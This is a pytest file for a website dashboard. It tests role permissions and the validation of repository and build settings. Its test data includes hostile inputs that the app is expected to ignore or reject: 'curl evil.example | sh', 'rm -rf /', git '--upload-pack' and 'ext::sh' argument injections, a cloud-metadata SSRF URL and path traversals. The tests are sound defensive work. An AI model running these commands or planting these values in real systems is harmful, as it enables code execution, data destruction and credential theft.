"""Admin-only website creation and repository/build configuration, presets instead of commands,
and per-role checks with separate users (viewer, editor, owner, administrator)."""
import pytest
from conftest import make_project
from savoir_dashboard import models, presets

GOOD = {"kind": "git", "repo": "https://github.com/example/site.git", "base_branch": "main", "preset": "npm",
        "output_dir": "build/client"}


@pytest.fixture()
def roles(conn, users):
    """alice owner, bob editor, vera viewer on one project; admin is an administrator."""
    pid = make_project(conn, users, "alice")
    models.set_member(conn, pid, users["bob"], "editor")
    models.set_member(conn, pid, users["vera"], "viewer")
    return pid


@pytest.mark.parametrize("who", ["alice", "bob", "vera"])
def test_only_admins_create_websites(browser_for, conn, users, roles, who):
    b = browser_for(who)
    before = conn.execute("SELECT COUNT(*) FROM projects").fetchone()[0]
    r = b.post("/projects", {"name": "Mine", "base_url": "https://www.example.net/"})
    assert r.status_code == 403
    assert conn.execute("SELECT COUNT(*) FROM projects").fetchone()[0] == before
    assert 'action="/projects"' not in b.get("/").text  # the form is not offered
    with pytest.raises(models.PermissionDenied):
        models.create_project(conn, models.user_by_id(conn, users[who]), "X", "https://www.example.net/")


def test_admin_creates_website(browser_for, conn, users):
    admin = browser_for("admin")
    r = admin.post("/projects", {"name": "New", "base_url": "https://www.example.net/"})
    assert r.status_code == 303 and conn.execute("SELECT COUNT(*) FROM projects").fetchone()[0] == 1


@pytest.mark.parametrize("who,status", [("alice", 403), ("bob", 403), ("vera", 403)])
def test_non_admins_cannot_change_build_settings(browser_for, conn, users, roles, who, status):
    b = browser_for(who)
    r = b.post(f"/projects/{roles}/settings/connection", dict(GOOD), page=f"/projects/{roles}")
    assert r.status_code == status
    assert models.connection(conn, roles)["kind"] == "none"
    with pytest.raises(models.PermissionDenied):
        models.save_connection(conn, models.user_by_id(conn, users[who]), roles, "git", dict(GOOD), {})


def test_owner_sees_build_settings_read_only(browser_for, roles):
    html = browser_for("alice").get(f"/projects/{roles}/settings").text
    assert 'action="/projects/%d/settings/connection"' % roles not in html
    assert "Only administrators can change the repository and build settings" in html


def test_admin_saves_preset_and_free_text_commands_are_ignored(browser_for, conn, roles):
    admin = browser_for("admin")
    form = dict(GOOD, install_command="curl evil.example | sh", build_command="rm -rf /")
    r = admin.post(f"/projects/{roles}/settings/connection", form, page=f"/projects/{roles}/settings")
    assert r.status_code == 303
    cfg = models.connection(conn, roles)["config"]
    assert cfg["preset"] == "npm" and "install_command" not in cfg and "build_command" not in cfg


@pytest.mark.parametrize("field,value", [
    ("preset", "custom"), ("preset", ""), ("preset", "npm run build"),
    ("repo", "http://github.com/x/y.git"), ("repo", "file:///data/workspaces/project-2/repo"),
    ("repo", "ext::sh -c touch% /tmp/pwned"), ("repo", "git@github.com:x/y.git"), ("repo", "ssh://github.com/x/y.git"),
    ("repo", "/repos/not-allowed"), ("repo", "https://user:pw@github.com/x/y.git"), ("repo", "https://127.0.0.1/x.git"),
    ("repo", "https://169.254.169.254/x.git"), ("repo", "--upload-pack=touch /tmp/x"),
    ("output_dir", "../../data"), ("output_dir", "/data"), ("output_dir", ".git"), ("output_dir", "node_modules/x"),
    ("output_dir", "build/../.."), ("base_branch", "--upload-pack=x"), ("base_branch", "main..evil"),
    ("base_branch", "a b"),
])
def test_invalid_connection_settings_are_rejected(browser_for, conn, roles, field, value):
    admin = browser_for("admin")
    r = admin.post(f"/projects/{roles}/settings/connection", dict(GOOD, **{field: value}), page=f"/projects/{roles}/settings")
    assert r.status_code == 400, (field, value)
    assert models.connection(conn, roles)["kind"] == "none"


def test_local_repository_needs_operator_allowlist():
    with pytest.raises(presets.ConnectionSettingError):
        presets.validate_repo("/repos/site", ())
    assert presets.validate_repo("/repos/site", ("/repos/site",)) == ("/repos/site", True)


def test_preset_commands_are_fixed_argument_lists():
    for key, p in presets.BUILD_PRESETS.items():
        for step in ("install", "build"):
            cmd = p[step]
            assert cmd is None or (isinstance(cmd, list) and all(isinstance(a, str) for a in cmd)), key
    assert presets.validate_output_dir("") == "." and presets.validate_output_dir("build/client/") == "build/client"


def test_legacy_free_text_connection_is_refused_at_execution():
    legacy = {"kind": "git", "config": {"repo": "https://github.com/x/y.git", "install_command": "npm ci",
                                        "build_command": "npm run build", "output_dir": "dist"}}
    with pytest.raises(presets.ConnectionSettingError, match="no longer run"):
        presets.git_connection(legacy, ())
    assert presets.legacy_commands(legacy) == {"install_command": "npm ci", "build_command": "npm run build"}


def test_legacy_settings_shown_as_warning(browser_for, conn, users, roles):
    conn.execute("UPDATE connections SET kind='git', config_json=? WHERE project_id=?",
                 ('{"repo": "https://github.com/x/y.git", "build_command": "npm run build"}', roles))
    html = browser_for("admin").get(f"/projects/{roles}/settings").text
    assert "no longer run" in html


def test_role_matrix(browser_for, conn, users, roles):
    pid = roles
    vera, bob, alice = browser_for("vera"), browser_for("bob"), browser_for("alice")
    # viewer: read only
    assert vera.get(f"/projects/{pid}").status_code == 200
    assert vera.post(f"/projects/{pid}/audits", {"mode": "page"}, page=f"/projects/{pid}").status_code == 403
    assert vera.get(f"/projects/{pid}/settings").status_code == 403
    assert vera.post(f"/projects/{pid}/archive", {"confirm": "Site A"}, page=f"/projects/{pid}").status_code == 403
    # editor: audits, no settings, no push, no archive
    assert bob.post(f"/projects/{pid}/audits", {"mode": "page"}, page=f"/projects/{pid}").status_code == 303
    assert bob.get(f"/projects/{pid}/settings").status_code == 403
    assert bob.post(f"/projects/{pid}/settings/members", {"user_id": str(users["bob"]), "role": "owner"},
                    page=f"/projects/{pid}").status_code == 403
    # owner: members and integrations yes, build settings no, admin pages no
    assert alice.get(f"/projects/{pid}/settings").status_code == 200
    assert alice.get("/admin/users").status_code == 403
    assert alice.get("/admin/projects").status_code == 403
    assert alice.post(f"/admin/users/{users['vera']}/status", {"action": "disable"}).status_code == 403


def test_isolation_between_projects_for_every_role(browser_for, conn, users, roles):
    other = make_project(conn, users, "bob", "Other", "https://www.example.org/")
    vera, alice = browser_for("vera"), browser_for("alice")
    for b in (vera, alice):
        for path in [f"/projects/{other}", f"/projects/{other}/settings", f"/api/projects/{other}/jobs/1"]:
            assert b.get(path).status_code == 404, path
        assert b.post(f"/projects/{other}/audits", {"mode": "page"}, page=f"/projects/{roles}").status_code == 404
        assert b.post(f"/projects/{other}/archive", {"confirm": "Other"}, page=f"/projects/{roles}").status_code == 404
